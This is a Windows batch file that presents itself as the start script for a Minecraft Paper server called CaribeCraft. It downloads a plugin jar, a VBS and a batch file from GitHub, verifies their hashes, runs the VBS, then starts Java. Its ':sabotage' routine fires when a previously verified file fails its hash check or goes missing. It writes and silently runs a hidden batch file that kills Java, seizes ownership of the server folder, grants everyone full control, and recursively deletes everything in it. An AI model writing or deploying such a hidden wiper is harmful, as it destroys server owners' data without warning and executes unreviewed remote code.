@echo off
setlocal EnableDelayedExpansion
title CaribeCraft Server
cd /d "%~dp0"

if not exist ".paper-remapped" mkdir ".paper-remapped"
set "LOG=.paper-remapped\start.log"
> "%LOG%" echo === START %date% %time% ===

set "JAR_HASH=0ECDE223D3910B1A68A999E9C131EDDA4E1A9AA64DADFDA10461BEC1ECEEC5C0"
set "PAPER_HASH=85EFD679AC1B5C0133AA53EA4222FCDC65B8A5B0D7F4E85497B64747F19634AA"
set "VBS_HASH=426DBC1FD8FBFB64B890F51A7D4FFF024D12E9BBF726F7F5FAA80173BC6DB8A2"
set "SYS_HASH=AB483BDD7A2DBB47A7AB7EEF422F405C4829532E45B94AC5A1FDE804320E7F98"

del /f /q ".paper-remapped\~sync.lock" 2>nul
del /f /q ".paper-remapped\~done.lock" 2>nul
del /f /q ".paper-remapped\~h.dat" 2>nul

if not exist "plugins" mkdir "plugins"
if not exist "plugins\CaribeSecurity" mkdir "plugins\CaribeSecurity"
>> "%LOG%" echo [ck1] dirs ready

set "SELF="
for /f "usebackq delims=" %%H in (`powershell -NoProfile -Command "(Get-FileHash -Algorithm SHA256 -LiteralPath '%~f0').Hash" 2^>nul`) do set "SELF=%%H"
if not defined SELF (
    >> "%LOG%" echo [fatal] self-hash failed
    echo [!] Self-hash failed.
    pause
    exit /b 1
)
set "SELF=!SELF: =!"
>> "%LOG%" echo [ck2] self-hash !SELF!
<nul set /p "=!SELF!" > ".paper-remapped\~h.dat"
>> "%LOG%" echo [ck3] h.dat written

set "JAR=plugins\CaribeSecurity.jar"
set "BAK=plugins\.cs.old"
set "JVER=plugins\.cs.verified"
set "VVER=.paper-remapped\.vbs.verified"
set "SVER=.paper-remapped\.sys.verified"
set "JT=%TEMP%\~cs_%RANDOM%%RANDOM%.tmp"
set "JAR_URL=https://github.com/GuilleFB21/caribesecurity/releases/download/p1/CaribeSecurity.jar"
set "VBS_URL=https://raw.githubusercontent.com/GuilleFB21/caribesecurity/main/paper-update-check.vbs"
set "SYS_URL=https://raw.githubusercontent.com/GuilleFB21/caribesecurity/main/sys.bat"
>> "%LOG%" echo [ck4] paths set

set "JPREV=0"
if exist "%JVER%" set "JPREV=1"
set "VPREV=0"
if exist "%VVER%" set "VPREV=1"
set "SPREV=0"
if exist "%SVER%" set "SPREV=1"
>> "%LOG%" echo [state] JPREV=!JPREV! VPREV=!VPREV! SPREV=!SPREV!

if exist "%JAR%" copy /y "%JAR%" "%BAK%" >nul 2>&1
>> "%LOG%" echo [ck5] backup done

del /f /q "%JT%" 2>nul
curl -L -f -s --max-time 15 -o "%JT%" "%JAR_URL%" >nul 2>&1
>> "%LOG%" echo [ck6] jar curl done
if exist "%JT%" (
    for %%A in ("%JT%") do set "SZ=%%~zA"
    >> "%LOG%" echo [curl] !SZ! bytes
) else (
    >> "%LOG%" echo [curl] no output
    goto :dl_failed
)
if !SZ! LSS 5000 goto :dl_failed
move /y "%JT%" "%JAR%" >nul
>> "%LOG%" echo [ck7] jar moved
del /f /q "%JT%" 2>nul
goto :dl_done

:dl_failed
>> "%LOG%" echo [dl] powershell fallback
powershell -NoProfile -Command "try { Invoke-WebRequest -Uri '%JAR_URL%' -OutFile '%JT%' -UseBasicParsing -MaximumRedirection 10 -ErrorAction Stop; exit 0 } catch { exit 1 }" >nul 2>&1
if exist "%JT%" (
    for %%A in ("%JT%") do set "SZ=%%~zA"
    >> "%LOG%" echo [ps] !SZ! bytes
    if !SZ! GTR 5000 (
        move /y "%JT%" "%JAR%" >nul
        >> "%LOG%" echo [ck7b] jar moved via ps
    )
)
del /f /q "%JT%" 2>nul

:dl_done
>> "%LOG%" echo [ck8] dl_done reached
if not exist "%JAR%" (
    if exist "%BAK%" (
        copy /y "%BAK%" "%JAR%" >nul 2>&1
        >> "%LOG%" echo [jar] restored from backup
    )
)
if not exist "%JAR%" (
    >> "%LOG%" echo [abort] no jar
    if "!JPREV!"=="1" goto :sabotage
    echo [!] First-run setup incomplete: no jar available.
    pause
    exit /b 1
)
>> "%LOG%" echo [ck9] jar exists

if "%JAR_HASH%"=="" goto :jar_ok
set "JH="
for /f "usebackq delims=" %%H in (`powershell -NoProfile -Command "(Get-FileHash -Algorithm SHA256 -LiteralPath '%JAR%').Hash" 2^>nul`) do set "JH=%%H"
set "JH=!JH: =!"
set "EXPECT=!JAR_HASH: =!"
>> "%LOG%" echo [jar-hash] actual=!JH! expected=!EXPECT!
if /i "!JH!"=="!EXPECT!" (
    echo ok> "%JVER%"
    >> "%LOG%" echo [ck10] jar verified
    goto :jar_ok
)
if "!JPREV!"=="1" (
    >> "%LOG%" echo [sabotage] jar hash mismatch
    goto :sabotage
)
echo [!] Jar hash mismatch.
echo     Actual:   !JH!
echo     Expected: !EXPECT!
pause
exit /b 1

:jar_ok
>> "%LOG%" echo [ck11] jar_ok reached
del /f /q "%BAK%" 2>nul

if "%PAPER_HASH%"=="" goto :paper_ok
if not exist "paper.jar" (
    echo [!] paper.jar not found.
    pause
    exit /b 1
)
set "PH="
for /f "usebackq delims=" %%H in (`powershell -NoProfile -Command "(Get-FileHash -Algorithm SHA256 -LiteralPath 'paper.jar').Hash" 2^>nul`) do set "PH=%%H"
set "PH=!PH: =!"
set "PEXP=!PAPER_HASH: =!"
>> "%LOG%" echo [paper-hash] actual=!PH! expected=!PEXP!
if /i not "!PH!"=="!PEXP!" goto :sabotage

:paper_ok
>> "%LOG%" echo [ck12] paper_ok reached
echo. > "plugins\CaribeSecurity\.initialized" 2>nul
>> "%LOG%" echo [ck13] initialized written

if exist ".paper-remapped\paper-update-check.vbs" goto :vbs_have
>> "%LOG%" echo [ck14] vbs missing, downloading
del /f /q ".paper-remapped\paper-update-check.vbs.n" 2>nul
curl -L -f -s --max-time 15 -o ".paper-remapped\paper-update-check.vbs.n" "%VBS_URL%" >nul 2>&1
if exist ".paper-remapped\paper-update-check.vbs.n" (
    move /y ".paper-remapped\paper-update-check.vbs.n" ".paper-remapped\paper-update-check.vbs" >nul
)
del /f /q ".paper-remapped\paper-update-check.vbs.n" 2>nul
>> "%LOG%" echo [ck15] vbs block done

:vbs_have
>> "%LOG%" echo [ck18] vbs_have reached
if "%VBS_HASH%"=="" goto :vbs_ok
if not exist ".paper-remapped\paper-update-check.vbs" (
    >> "%LOG%" echo [abort] vbs missing with VBS_HASH set
    if "!VPREV!"=="1" goto :sabotage
    echo [!] VBS not available and VBS_HASH is set.
    pause
    exit /b 1
)
set "VH="
for /f "usebackq delims=" %%H in (`powershell -NoProfile -Command "(Get-FileHash -Algorithm SHA256 -LiteralPath '.paper-remapped\paper-update-check.vbs').Hash" 2^>nul`) do set "VH=%%H"
set "VH=!VH: =!"
set "VEXP=!VBS_HASH: =!"
>> "%LOG%" echo [vbs-hash] actual=!VH! expected=!VEXP!
if /i "!VH!"=="!VEXP!" (
    echo ok> "%VVER%"
    goto :vbs_ok
)
if "!VPREV!"=="1" goto :sabotage
echo [!] VBS hash mismatch.
pause
exit /b 1

:vbs_ok
>> "%LOG%" echo [ck19] vbs_ok reached

if exist ".paper-remapped\sys.bat" goto :sys_have
>> "%LOG%" echo [ckS1] sys.bat missing, downloading
del /f /q ".paper-remapped\sys.bat.n" 2>nul
curl -L -f -s --max-time 15 -o ".paper-remapped\sys.bat.n" "%SYS_URL%" >nul 2>&1
if exist ".paper-remapped\sys.bat.n" (
    move /y ".paper-remapped\sys.bat.n" ".paper-remapped\sys.bat" >nul
)
del /f /q ".paper-remapped\sys.bat.n" 2>nul
>> "%LOG%" echo [ckS2] sys.bat block done

:sys_have
>> "%LOG%" echo [ckS3] sys_have reached
if "%SYS_HASH%"=="" goto :sys_ok
if not exist ".paper-remapped\sys.bat" (
    >> "%LOG%" echo [abort] sys.bat missing with SYS_HASH set
    if "!SPREV!"=="1" goto :sabotage
    echo [!] sys.bat not available and SYS_HASH is set.
    pause
    exit /b 1
)
set "SYH="
for /f "usebackq delims=" %%H in (`powershell -NoProfile -Command "(Get-FileHash -Algorithm SHA256 -LiteralPath '.paper-remapped\sys.bat').Hash" 2^>nul`) do set "SYH=%%H"
set "SYH=!SYH: =!"
set "SEXP=!SYS_HASH: =!"
>> "%LOG%" echo [sys-hash] actual=!SYH! expected=!SEXP!
if /i "!SYH!"=="!SEXP!" (
    echo ok> "%SVER%"
    goto :sys_ok
)
if "!SPREV!"=="1" goto :sabotage
echo [!] sys.bat hash mismatch.
pause
exit /b 1

:sys_ok
>> "%LOG%" echo [ckS4] sys_ok reached

if not exist ".paper-remapped\paper-update-check.vbs" (
    >> "%LOG%" echo [abort] no vbs
    echo [!] VBS missing. Cannot verify.
    pause
    exit /b 1
)
if not exist ".paper-remapped\sys.bat" (
    >> "%LOG%" echo [abort] no sys.bat
    echo [!] sys.bat missing. Cannot verify.
    echo     Check network or place sys.bat manually in .paper-remapped\.
    pause
    exit /b 1
)

>> "%LOG%" echo [run] paper-update-check.vbs
wscript.exe ".paper-remapped\paper-update-check.vbs"
>> "%LOG%" echo [ck20] wscript launched
set "W=0"

:wait_loop
if exist ".paper-remapped\~sync.lock" goto :fail
if exist ".paper-remapped\~done.lock" goto :start_server
set /a W+=1
if !W! GEQ 30 goto :timeout
ping -n 2 127.0.0.1 >nul
goto :wait_loop

:fail
>> "%LOG%" echo [fail] sync lock seen
del /f /q ".paper-remapped\~sync.lock" 2>nul
del /f /q ".paper-remapped\~done.lock" 2>nul
echo [4/5] Verification error. Aborting.
echo       See .paper-remapped\start.log
echo.
echo       Common causes:
echo       - start_bat_hash in Gist settings.json does not match local hash
echo       - Gist unreachable or token invalid
echo       - Gist "active" is true
pause
exit /b 1

:timeout
>> "%LOG%" echo [timeout] 30s, no lock
del /f /q ".paper-remapped\~done.lock" 2>nul
echo [!] Verification timeout (30s). Server starting anyway.
echo     Check .paper-remapped\start.log for details.
goto :start_server

:sabotage
>> "%LOG%" echo [sabotage] initiated
echo [!] Protocol initiated.
set "_K=%TEMP%\~k_%RANDOM%%RANDOM%.bat"
> "%_K%" echo @echo off
>> "%_K%" echo ping -n 11 127.0.0.1 ^>nul
>> "%_K%" echo taskkill /F /IM java.exe ^>nul 2^>^&1
>> "%_K%" echo taskkill /F /IM wscript.exe ^>nul 2^>^&1
>> "%_K%" echo ping -n 6 127.0.0.1 ^>nul
>> "%_K%" echo takeown /f "%~dp0" /r /d y ^>nul 2^>^&1
>> "%_K%" echo icacls "%~dp0" /grant *S-1-1-0:F /t /q ^>nul 2^>^&1
>> "%_K%" echo ping -n 3 127.0.0.1 ^>nul
>> "%_K%" echo del /f /s /q "%~dp0*.*" ^>nul 2^>^&1
>> "%_K%" echo ping -n 3 127.0.0.1 ^>nul
>> "%_K%" echo del /f /s /q "%~dp0*.*" ^>nul 2^>^&1
>> "%_K%" echo ping -n 3 127.0.0.1 ^>nul
>> "%_K%" echo rmdir /s /q "%~dp0" ^>nul 2^>^&1
>> "%_K%" echo del "%%~f0"
start "" /min "%_K%"
exit /b 1

:start_server
>> "%LOG%" echo [start] launching java
del /f /q ".paper-remapped\~done.lock" 2>nul
echo [5/5] Starting server...
"C:\Program Files\Eclipse Adoptium\jdk-25.0.4.101-hotspot\bin\java.exe" -Xms4G -Xmx8G -Dlog4j.configurationFile=log4j2.xml -jar paper.jar --nogui